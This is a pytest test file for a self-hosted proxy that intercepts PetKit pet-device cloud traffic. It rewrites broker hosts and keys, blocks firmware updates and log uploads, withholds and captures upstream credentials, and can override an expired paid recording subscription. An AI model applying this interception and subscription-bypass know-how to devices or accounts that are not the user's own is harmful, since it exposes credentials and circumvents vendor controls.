    raw = json.dumps({"params": {"petkit": PETKIT_BROKER, "ali": ALI_BROKER}}).encode()
    result = redact_mqtt(raw, topic="/sys/pk/dn/thing/service/set", policy=_policy())
    assert result.captured["mqtt"]["product_key"] == "alikey"
    assert "petsecret" not in result.body.decode()


def test_flat_esp32_reply_has_its_upstream_instance_id_replaced():
    """The flat shape PetKit answers a T4 with, carrying an `iotInstanceId`
    distinct from its `productKey` — both must be the key we hand out, and the
    standby host must follow the same broker decision as `mqttHost`."""
    device = Device(device_type="t4", petkit_id=400062421, serial_number="SNT4")
    flat = {"result": {
        "id": 400062421, "deviceName": "realdn", "deviceSecret": "realsecret",
        "iotPlatform": "ALI", "productKey": "a54dw3GX0NZ", "iotInstanceId": "iot-06z00upstream",
        "mqttHost": "a54dw3GX0NZ.iot-as-mqtt.eu-central-1.aliyuncs.com",
        "standbyMqttHost": "backup.example", "regionId": "eu-central-1",
    }}
    body, result = _run(flat, endpoint="/6/t4/dev_iot_device_info", policy=_policy(device=device))
    block = body["result"]
    handed_host = "petkit-local-http.iot-as-mqtt.eu-central-1.aliyuncs.com"
    assert block["productKey"] == block["iotInstanceId"] == payloads.HTTP_ONLY_PRODUCT_KEY
    assert block["mqttHost"] == block["standbyMqttHost"] == handed_host
    assert "iot-06z00upstream" not in json.dumps(body)
    assert result.captured["mqtt"]["iot_instance_id"] == "iot-06z00upstream"
    assert result.captured["mqtt"]["product_key"] == "a54dw3GX0NZ"


def test_a_dropped_result_keeps_the_key_the_firmware_expects():
    """Every endpoint's answer has a `result`; shipping a body without one is a
    shape no device has ever been sent."""
    body, _ = _run({"result": {"otaUrl": "https://petkt.com/fw.bin"}})
    assert body == {"result": {}}


def test_a_zip_firmware_container_still_needs_a_sibling():
    """`.zip` is a common firmware container and a common everything-else, so
    the extension alone is never evidence."""
    plain = {"result": {"url": "https://cdn.petkt.com/sounds/pack.zip"}}
    body, result = _run(plain)
    assert body == plain and result.records == []

    body, result = _run({"result": {"url": "https://petkt.com/fw/t5.zip", "md5": "abc"}})
    assert body == {"result": {}}
    assert [r.rule for r in result.blocked] == [RULE_OTA]


# --- what the real cloud actually does to a taken-over device ---------------
#
# Captured from hardware on 2026-07-27: a T5 whose session was issued by us
# gets HTTP 200 + `{"error": {"code": 704, "msg": "安全校验失败"}}` on every
# session-bearing endpoint. Only the serial-addressed ones (dev_signup,
# dev_only_iot_device_info_v2, dev_video_device_info) answer normally.

REFUSAL = '{"error":{"code":704,"msg":"安全校验失败"}}'.encode()


def test_cloud_error_is_recognised_despite_the_200():
    from petkit_local.http.redact import cloud_error
    err = cloud_error(REFUSAL)
    assert err is not None and err["code"] == 704


@pytest.mark.parametrize("body", [
    b'{"result": {}}', b'{"result": []}', b"not json", b"", b'{"error": "a string"}',
    b'{"error": {"msg": "no code"}}',
])
def test_cloud_error_does_not_fire_on_anything_else(body):
    from petkit_local.http.redact import cloud_error
    assert cloud_error(body) is None


def test_serverinfo_is_forced_to_ours_even_when_upstream_omits_it():
    """The content rule can replace an `apiServers` it finds; it cannot repair an
    answer that has none. A device handed a serverinfo with no server list
    restarts its boot sequence every ~2.4s — observed on hardware."""
    device = _device()
    result = redact_body(REFUSAL, endpoint="/6/t5/dev_serverinfo",
                         policy=_policy(device=device))
    body = json.loads(result.body)

    assert body == payloads.to_serverinfo(device, API_URL)
    assert body["result"]["apiServers"] == [API_URL]
    assert [r.rule for r in result.records] == [RULE_SERVER]


def test_serverinfo_is_forced_even_when_upstream_answers_normally():
    """It is the one endpoint answered from our values whatever came back."""
    body, result = _run({"result": {"apiServers": ["https://api-eu.petkt.com/6/"],
                                    "nextTick": 300, "linked": 1}},
                        endpoint="/6/dev_serverinfo")
    assert body["result"]["apiServers"] == [API_URL]
    assert body["result"]["nextTick"] == 3600  # ours, not upstream's


# --- log upload (privacy) ---------------------------------------------------

def test_the_device_log_is_never_uploaded_to_petkit():
    """Observed on hardware: with a real token the device PUTs `devRun.log` to
    PetKit's OSS. That log is a full request transcript — every URL, this
    add-on's LAN address, the `X-Device` signatures — so it hands the cloud a
    complete picture of the takeover."""
    real_token = {"result": {"type": "ali", "data": {"token": "CAISkgN1q6Ft5B2yfSjIr5qDB86"}}}
    body, result = _run(real_token, endpoint="/6/t5/dev_upload_log_token")

    assert body == {"result": {}}
    assert "CAISkgN" not in json.dumps(body)
    assert [r.rule for r in result.records] == ["log_upload"]
    # Routine housekeeping, not an attempt by the cloud.
    assert result.blocked == []


def test_the_upload_acknowledgement_keeps_the_cloud_s_own_shape():
    """`dev_upload_log` only acknowledges; there is no token in it to withhold.
    It is answered with the bare STRING result the real cloud sends rather than
    the empty object, which is what `handlers/upload_log.py` sends too — the
    firmware was written against that shape."""
    body, result = _run({"result": "success"}, endpoint="/6/t5/dev_upload_log")

    assert body == {"result": "success"}
    assert [r.rule for r in result.records] == ["log_upload"]
    assert result.blocked == []


def test_a_device_that_collects_locally_is_handed_our_bucket_not_petkit_s():
    """Collection on means the guard substitutes OUR token instead of an empty
    result. Upstream's credential is withheld just as completely, and the log
    now comes to us rather than to nobody — the guard is not weakened by it."""
    real_token = {"result": {"type": "ali", "data": {"token": "CAISkgN1q6Ft5B2yfSjIr5qDB86",
                                                    "bucketName": "petkit-storage-binary-prod-eu",
                                                    "endPoint": "oss-eu-central-1.aliyuncs.com"}}}
    policy = _policy()
    policy.device.config["log_upload_enabled"] = True
    policy.bucket_endpoint = "https://192.0.2.199:9000"
    body, result = _run(real_token, endpoint="/6/t5/dev_upload_log_token", policy=policy)

    assert "CAISkgN" not in json.dumps(body)
    assert "aliyuncs.com" not in json.dumps(body)
    data = body["result"]["data"]
    assert f"{data['bucketName']}.{data['endPoint']}" == "192.0.2.199:9000"
    assert [r.rule for r in result.records] == ["log_upload"]
    assert result.blocked == []


def test_collecting_locally_still_declines_when_the_bucket_has_no_address():
    """An install whose Supervisor host-IP lookup failed has no
    `bucket_endpoint` at all. There is nowhere to send the device, so it gets
    the same empty result as with collection off — never upstream's token."""
    real_token = {"result": {"type": "ali", "data": {"token": "CAISkgN1q6Ft5B2"}}}
    policy = _policy()
    policy.device.config["log_upload_enabled"] = True
    policy.bucket_endpoint = ""
    body, result = _run(real_token, endpoint="/6/t5/dev_upload_log_token", policy=policy)

    assert body == {"result": {}}
    assert [r.rule for r in result.records] == ["log_upload"]


def test_the_real_token_is_still_captured_for_study():
    """Withheld from the device, not from us — the token format is exactly the
    sort of thing proxy mode exists to record."""
    real_token = {"result": {"type": "ali", "data": {"token": "CAISkgN1q6Ft5B2"}}}
    _, result = _run(real_token, endpoint="/6/t5/dev_upload_log_token")
    assert result.records[0].original == real_token


def test_log_upload_guard_can_be_switched_off():
    payload = {"result": {"type": "ali", "data": {"token": "CAISkgN1q6Ft5B2"}}}
    body, result = _run(payload, endpoint="/6/t5/dev_upload_log_token",
                        policy=_policy(block_log_upload=False))
    assert body == payload
    assert result.records == []


def test_an_sts_capability_list_and_a_subscription_list_are_not_confused():
    """Both are keyed `capability[]` and they are different things.

    One carries upload credentials (`cycleType`, `primaryParUrl`), the other a
    cloud-storage window (`name`, `indate`). Matching on the key alone had the
    STS rule replace a subscription window with a credential list.
    """
    subscription = {"capability": [{"name": "fullVideo", "workTime": 1, "indate": 2}]}
    out, result = _run(dict(subscription))
    assert out["capability"] == subscription["capability"], "the STS rule ate a subscription"
    assert not result.records


def test_the_cvr_window_is_left_alone_unless_the_toggle_is_on():
    """An expired window from PetKit is a fact about somebody's account, so
    overriding it is a decision rather than a transport detail — off until
    asked for. On, a lapsed subscription stops silently disabling recording."""
    expired = {"capacity": [{"name": "fullVideo", "workTime": 1, "indate": 2}],
               "cloudProduct": {"workIndate": 2, "chargeType": "PAID"}}

    kept, _ = _run(dict(expired))
    assert kept["capacity"] == expired["capacity"]

    swapped, result = _run(dict(expired), policy=_policy(local_cvr_window=True))
    assert swapped["capacity"] != expired["capacity"]
    assert swapped["cloudProduct"]["chargeType"] == "LOCAL"
    assert any(r.rule == RULE_OSS_STS for r in result.records)
